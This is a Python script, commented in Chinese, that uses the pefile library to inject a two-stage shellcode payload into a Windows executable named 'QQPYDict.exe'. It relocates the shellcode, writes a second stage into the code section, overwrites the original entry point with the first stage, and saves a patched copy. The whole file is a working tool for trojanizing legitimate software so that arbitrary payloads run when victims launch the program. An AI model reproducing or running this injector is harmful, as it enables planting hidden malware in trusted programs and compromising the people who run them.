#!/usr/bin/env python3
import pefile
from pefile import PE
import json
import struct
import os

# --- 配置 ---
TARGET_PE = "QQPYDict.exe"
SHELLCODE_FILE = "shellcode-payload.bin"
JSON_FILE = "shellcode_info.json"
OUTPUT_PE = "abcpatched_final.exe"

def find_iat_entry_va(pe, target_dll, target_api):
    """
    在PE文件的IAT中查找指定API条目本身的虚拟地址(VA)。
    """
    print(f"[*] Searching for IAT entry VA of {target_api} in {target_dll}...")
    if not hasattr(pe, 'DIRECTORY_ENTRY_IMPORT'):
        print("[!] Error: Target PE has no import table.")
        return None
    
    for entry in pe.DIRECTORY_ENTRY_IMPORT:
        if entry.dll.decode('utf-8').lower() == target_dll.lower():
            for imp in entry.imports:
                if imp.name and imp.name.decode('utf-8').lower() == target_api.lower():
                    # imp.address 就是 IAT 中该函数条目的 VA
                    print(f"    - [SUCCESS] Found IAT entry for {target_api} at VA: 0x{imp.address:08X}")
                    return imp.address
    
    print(f"    - [!] Error: Could not find IAT entry for {target_api}.")
    return None

二段SHELLCODE_FILE = "second.bin"
二段JSON_FILE = "second.json"

def add_func_InitEnv(pe: PE)-> int:
    start_rva = 0x1250
    file_start = pe.get_offset_from_rva(start_rva)
    start_runtime_va = 0x1250+pe.OPTIONAL_HEADER.ImageBase
    with open(二段SHELLCODE_FILE, 'rb') as f:
        二段shellcode_bytes = f.read()

    with open(二段JSON_FILE, 'r') as f:
        二段shellcode_info = json.load(f)

    二段patched_shellcode = bytearray(二段shellcode_bytes)

    # 重定位的基址是整个 shellcode 块的起始运行时地址
    for reloc_offset in 二段shellcode_info['relocations']:
        current_val_bytes = 二段patched_shellcode[reloc_offset : reloc_offset + 4]
        relative_offset = struct.unpack('<L', current_val_bytes)[0]
        
        # 计算最终的绝对地址：基地址 + 相对偏移
        final_addr = start_runtime_va + relative_offset
        
        # 将计算出的绝对地址写回shellcode
        二段patched_shellcode[reloc_offset : reloc_offset + 4] = struct.pack('<L', final_addr)
        print(f"    - Relocated address at shellcode offset {reloc_offset}: original relative offset 0x{relative_offset:X} -> final VA 0x{final_addr:X}")

    pe.set_bytes_at_offset(file_start, bytes(二段patched_shellcode))
    return start_runtime_va+二段shellcode_info["exports"]["InitEnv"]

def main():
    # --- 步骤 1: 加载文件 ---
    try:
        print(f"[*] Loading target PE: {TARGET_PE}")
        pe = pefile.PE(TARGET_PE)
        
        print(f"[*] Loading shellcode: {SHELLCODE_FILE}")
        with open(SHELLCODE_FILE, 'rb') as f:
            shellcode_bytes = f.read()

        print(f"[*] Loading metadata: {JSON_FILE}")
        with open(JSON_FILE, 'r') as f:
            shellcode_info = json.load(f)
    except Exception as e:
        print(f"[!] Failed during file loading: {e}")
        return

    # --- 步骤 2: 找到OEP信息 ---
    original_oep_rva = 0x15c0
    try:
        original_oep_offset = pe.get_offset_from_rva(original_oep_rva)
    except pefile.PEFormatError:
        print(f"[!] Error: Cannot map Entry Point RVA 0x{original_oep_rva:X} to a file offset.")
        pe.close()
        return



    # --- 步骤 3: 修复 Shellcode ---
    print("\n[*] Patching shellcode...")
    
    patched_shellcode:bytearray = bytearray(shellcode_bytes)

    # --- 步骤 3.2: 使用正确的基址进行重定位 ---
    print("\n[*] Performing relocations...")
    # 重定位的基址是整个 shellcode 块的起始运行时地址
    shellcode_runtime_base_va = pe.OPTIONAL_HEADER.ImageBase + original_oep_rva
    print(f"    - Shellcode runtime base VA for relocation is: 0x{shellcode_runtime_base_va:X} (ImageBase + OEP RVA)")
    
    for reloc_offset in shellcode_info['relocations']:
        current_val_bytes = patched_shellcode[reloc_offset : reloc_offset + 4]
        relative_offset = struct.unpack('<L', current_val_bytes)[0]
        
        # 计算最终的绝对地址：基地址 + 相对偏移
        final_addr = shellcode_runtime_base_va + relative_offset
        
        # 将计算出的绝对地址写回shellcode
        patched_shellcode[reloc_offset : reloc_offset + 4] = struct.pack('<L', final_addr)
        print(f"    - Relocated address at shellcode offset {reloc_offset}: original relative offset 0x{relative_offset:X} -> final VA 0x{final_addr:X}")

    init_env_rva: int = add_func_InitEnv(pe)
    env字节位置:int = shellcode_info['exports']['m_pfn_InitEnv']
    patched_shellcode[env字节位置:env字节位置+4] = struct.pack('<L', init_env_rva)

    
    # 4.2 直接覆盖字节
    pe.set_bytes_at_offset(original_oep_offset, bytes(patched_shellcode))

    # --- 步骤 5: 保存修改后的文件 ---
    try:
        print(f"\n[*] Writing final patched PE to: {OUTPUT_PE}")
        pe.write(OUTPUT_PE)
        print(f"\n[SUCCESS] PE file '{OUTPUT_PE}' patched successfully.")
    except Exception as e:
        print(f"[!] Failed to write output file: {e}")
    finally:
        pe.close()


if __name__ == '__main__':
    main()